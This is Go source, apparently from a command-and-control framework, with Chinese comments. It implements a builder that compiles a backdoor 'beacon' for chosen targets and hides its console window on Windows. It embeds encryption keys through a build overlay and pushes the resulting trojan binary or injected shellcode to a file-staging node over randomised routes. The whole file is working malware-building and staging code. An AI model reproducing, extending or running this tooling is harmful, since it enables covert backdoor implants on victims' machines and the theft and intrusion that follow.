	// 编译目录与源码树先统一转成绝对路径。
	//
	// `go build` 的 -overlay / -o 参数若是相对路径，会按 cmd.Dir（源码树）解析；
	// 而 work_dir 缺省时由 beacon_src 推导、相对路径以**调用方 cwd** 为基准——
	// 两者基准不同，相对路径会让 overlay 与产物落到错误位置（实机踩到：
	// work_dir 留空 + beacon_src 用相对路径时编译直接报
	// `reading overlay: open …: no such file or directory`）。
	workRoot, err := filepath.Abs(b.workRoot())
	if err != nil {
		return nil, fmt.Errorf("解析编译工作目录失败：%w", err)
	}
	beaconSrc, err := filepath.Abs(b.cfg.BeaconSrc)
	if err != nil {
		return nil, fmt.Errorf("解析后门源码树路径失败：%w", err)
	}
	// 编译工作目录必须先存在：MkdirTemp 只创建临时子目录，不会补父目录。
	if err := os.MkdirAll(workRoot, 0o700); err != nil {
		return nil, fmt.Errorf("创建编译工作目录失败：%w", err)
	}
	workDir, err := os.MkdirTemp(workRoot, "xt-leaf-")
	if err != nil {
		return nil, fmt.Errorf("创建编译临时目录失败：%w", err)
	}
	filename := "xt-beacon-" + targetOS + "-" + targetArch
	if targetOS == "windows" {
		filename += ".exe"
	}
	outPath := filepath.Join(workDir, filename)

	// 标志必须全在包路径之前：go build 把 "." 之后的参数当成包路径。
	//
	// Windows 目标默认 `-H=windowsgui`：PE 子系统是 GUI，系统不会为进程创建
	// 控制台窗口（从源头消除黑窗），也不需要任何运行期“隐藏窗口”调用。
	args := []string{"build", "-trimpath", "-ldflags", buildLDFlags(targetOS, compileOptions)}
	// 注入配置：用 overlay 替换掉后门模块里的 config_default.go。
	//
	// 不用 -ldflags "-X main.embeddedConfig=…"：配置会进编译进程的 argv，
	// 而 /proc/<pid>/cmdline 默认对同机所有用户可读——PSK 与 per-link link_key
	// 会在编译的那几秒里被本机任意用户抄走。overlay 走文件，不经 argv。
	if leaf != nil {
		overlay, err := b.writeConfigOverlay(workDir, leaf)
		if err != nil {
			_ = os.RemoveAll(workDir)
			return nil, err
		}
		args = append(args, "-overlay", overlay)
	}
	args = append(args, "-o", outPath, ".")

	buildCtx, cancel := compileCtx(ctx)
	defer cancel()
	cmd := exec.CommandContext(buildCtx, goBin, args...)
	cmd.Dir = beaconSrc
	cmd.Env = append(b.compileEnv(),
		"GOOS="+targetOS,
		"GOARCH="+targetArch,
		"CGO_ENABLED=0",
		"GOROOT="+goroot,
		"GOFLAGS=-mod=mod",
		"GOPROXY=off",
	)
	var stderr strings.Builder
	cmd.Stderr = &stderr
	cmd.Stdout = io.Discard
	if err := cmd.Run(); err != nil {
		_ = os.RemoveAll(workDir)
		return nil, fmt.Errorf("编译失败：%v：%s", err, strings.TrimSpace(stderr.String()))
	}

	info, err := os.Stat(outPath)
	if err != nil {
		_ = os.RemoveAll(workDir)
		return nil, fmt.Errorf("编译产物不存在：%w", err)
	}
	sum, err := fileSHA256(outPath)
	if err != nil {
		_ = os.RemoveAll(workDir)
		return nil, err
	}
	return &builtPayload{
		dir:       workDir,
		path:      outPath,
		filename:  filename,
		sha256:    sum,
		sizeBytes: info.Size(),
		artifact: artifact{
			filename:  filename,
			sha256:    sum,
			sizeBytes: info.Size(),
		},
	}, nil
}

// writeConfigOverlay 把编译期配置写成一份 config_default.go，并用 overlay 覆盖
// 后门模块里的同名文件。
//
// 返回 overlay JSON 的路径（临时文件，调用方随 workDir 一起清）。
func (b *payloadBuilder) writeConfigOverlay(workDir string, leaf *leafConfig) (string, error) {
	raw, err := json.Marshal(leaf)
	if err != nil {
		return "", fmt.Errorf("序列化编译期配置失败：%w", err)
	}
	encoded := base64.StdEncoding.EncodeToString(raw)
	source := `package main

// 由构建器生成：编译期注入的配置（base64 的 JSON）。
const embeddedConfigValue = "` + encoded + `"
`
	genPath := filepath.Join(workDir, "config_default.go")
	if err := os.WriteFile(genPath, []byte(source), 0o600); err != nil {
		return "", fmt.Errorf("写入编译期配置失败：%w", err)
	}
	target, err := filepath.Abs(filepath.Join(b.cfg.BeaconSrc, "config_default.go"))
	if err != nil {
		return "", fmt.Errorf("解析后门源码路径失败：%w", err)
	}
	overlay := map[string]any{
		"Replace": map[string]string{target: genPath},
	}
	blob, err := json.Marshal(overlay)
	if err != nil {
		return "", fmt.Errorf("序列化 overlay 失败：%w", err)
	}
	overlayPath := filepath.Join(workDir, "overlay.json")
	if err := os.WriteFile(overlayPath, blob, 0o600); err != nil {
		return "", fmt.Errorf("写入 overlay 失败：%w", err)
	}
	return overlayPath, nil
}

// compileEnv 返回编译进程的环境变量。
//
// systemd 服务默认不带 HOME / XDG_CACHE_HOME（实测 systemd 单元的 environ 里
// 只有 PATH / LANG / USER 等少量项），Go 工具链会因找不到 build cache 直接失败：
//
//	build cache is required, but could not be located: GOCACHE is not defined ...
//
// 这里为缺省项补上**工程目录内**的可写路径（GOCACHE / GOPATH / HOME 都落到
// work_dir 下，随部署目录一起受权限保护）。缓存跨重启复用，首次编译之后
// 每次编译都是热缓存（实测冷缓存 ~4.6s，热缓存 ~0.15s）。
func (b *payloadBuilder) compileEnv() []string {
	env := os.Environ()
	work := b.workRoot()
	// Go 工具链要求 GOCACHE / GOPATH 是绝对路径：work_dir 可能是相对路径
	// （缺省值由 beacon_src 推导），这里补全成绝对路径再写进环境。
	if abs, err := filepath.Abs(work); err == nil {
		work = abs
	}
	if strings.TrimSpace(os.Getenv("GOCACHE")) == "" {
		env = append(env, "GOCACHE="+filepath.Join(work, "gocache"))
	}
	if strings.TrimSpace(os.Getenv("GOPATH")) == "" {
		env = append(env, "GOPATH="+filepath.Join(work, "gopath"))
	}
	if strings.TrimSpace(os.Getenv("HOME")) == "" && strings.TrimSpace(os.Getenv("XDG_CACHE_HOME")) == "" {
		home := filepath.Join(work, "home")
		env = append(env, "HOME="+home, "XDG_CACHE_HOME="+filepath.Join(home, ".cache"))
	}
	return env
}

// workRoot 返回编译临时目录的根。
func (b *payloadBuilder) workRoot() string {
	if strings.TrimSpace(b.cfg.WorkDir) != "" {
		return b.cfg.WorkDir
	}
	return filepath.Join(filepath.Dir(strings.TrimSpace(b.cfg.BeaconSrc)), "build")
}

// fileSHA256 算文件的 sha256（hex）。
func fileSHA256(path string) (string, error) {
	f, err := os.Open(path)
	if err != nil {
		return "", fmt.Errorf("打开编译产物失败：%w", err)
	}
	defer f.Close()
	h := sha256.New()
	if _, err := io.Copy(h, f); err != nil {
		return "", fmt.Errorf("计算产物摘要失败：%w", err)
	}
	return hex.EncodeToString(h.Sum(nil)), nil
}

// pushArtifact 把产物推到文件节点数据面。
//
// 凭据握手 → 分片上传 → 凭据失效。文件节点在握手应答里回带对象 key。
func (b *payloadBuilder) pushArtifact(ctx context.Context, grants *pb.ArtifactPushGrants, fileMetaJSON string, built *builtPayload, operator string) (string, error) {
	route, err := pushRouteOf(fileMetaJSON)
	if err != nil {
		return "", err
	}
	client := beaconsdk.NewFSClient(grants.GetBeaconAddr(), route)
	defer client.Close()
	if err := client.Handshake(grants.GetTrojanCredential(), beaconsdk.FSOpPush); err != nil {
		return "", fmt.Errorf("文件节点握手失败：%w", err)
	}
	f, err := os.Open(built.path)
	if err != nil {
		return "", fmt.Errorf("打开编译产物失败：%w", err)
	}
	defer f.Close()
	// 元数据：operator|arch|payload_salt（文件节点按凭据绑定的类别登记）。
	extra := fmt.Sprintf("%s|%s|%s", operator, built.filename, "")
	objectKey, err := client.PushObject(f, built.sizeBytes, built.filename, extra)
	if err != nil {
		return "", fmt.Errorf("推送产物失败：%w", err)
	}
	if strings.TrimSpace(objectKey) == "" {
		return "", errors.New("文件节点未返回对象 key")
	}
	return objectKey, nil
}

// pushArtifactData 把内存里的产物字节推到文件节点数据面。
//
// 与 pushArtifact 同一条凭据握手 / 分片上传链路，区别只在于数据来自内存：
// 注入/克隆的 shellcode 是 hex 文本（不落盘），推送时用本次凭据决定落点
// （trojan 凭据 → 后门产物分区；shellcode 凭据 → 常驻或中转分区）。
func (b *payloadBuilder) pushArtifactData(ctx context.Context, grants *pb.ArtifactPushGrants, fileMetaJSON, credential, filename string, data []byte, extra string) (string, error) {
	if strings.TrimSpace(credential) == "" {
		return "", errors.New("缺少产物推送凭据")
	}
	if len(data) == 0 {
		return "", errors.New("产物内容为空")
	}
	route, err := pushRouteOf(fileMetaJSON)
	if err != nil {
		return "", err
	}
	client := beaconsdk.NewFSClient(grants.GetBeaconAddr(), route)
	defer client.Close()
	if err := client.Handshake(credential, beaconsdk.FSOpPush); err != nil {
		return "", fmt.Errorf("文件节点握手失败：%w", err)
	}
	objectKey, err := client.PushObject(bytes.NewReader(data), int64(len(data)), filename, extra)
	if err != nil {
		return "", fmt.Errorf("推送产物失败：%w", err)
	}
	if strings.TrimSpace(objectKey) == "" {
		return "", errors.New("文件节点未返回对象 key")
	}
	return objectKey, nil
}

// pushRouteOf 从文件节点的 meta_json 里取 HTTP 推送路由。//
// 文件节点的数据面有 7 条随机路由，下标 4 是 HTTP 兜底的推送路由；监听器用
// HTTP 传输（beaconsdk 的文件面客户端只有 HTTP 形态）。
func pushRouteOf(fileMetaJSON string) (string, error) {
	raw := strings.TrimSpace(fileMetaJSON)
	if raw == "" {
		return "", errors.New("缺少文件节点 meta_json（无法确定数据面推送路由）")
	}
	var meta workersdk.FileMeta
	if err := json.Unmarshal([]byte(raw), &meta); err != nil {
		return "", fmt.Errorf("文件节点 meta_json 非法：%w", err)
	}
	if len(meta.Routes) <= routes.IdxHTTPPush {
		return "", fmt.Errorf("文件节点的数据面路由不足（%d 条），无法确定推送路由", len(meta.Routes))
	}
	route := strings.TrimSpace(meta.Routes[routes.IdxHTTPPush])
	if route == "" {
		return "", errors.New("文件节点的推送路由为空")
	}
	return route, nil
}

// compileTimeout 是单次编译的超时（秒）。
const compileTimeout = 300

// compileCtx 派生带超时的编译上下文。
func compileCtx(parent context.Context) (context.Context, context.CancelFunc) {
	return context.WithTimeout(parent, compileTimeout*time.Second)
}
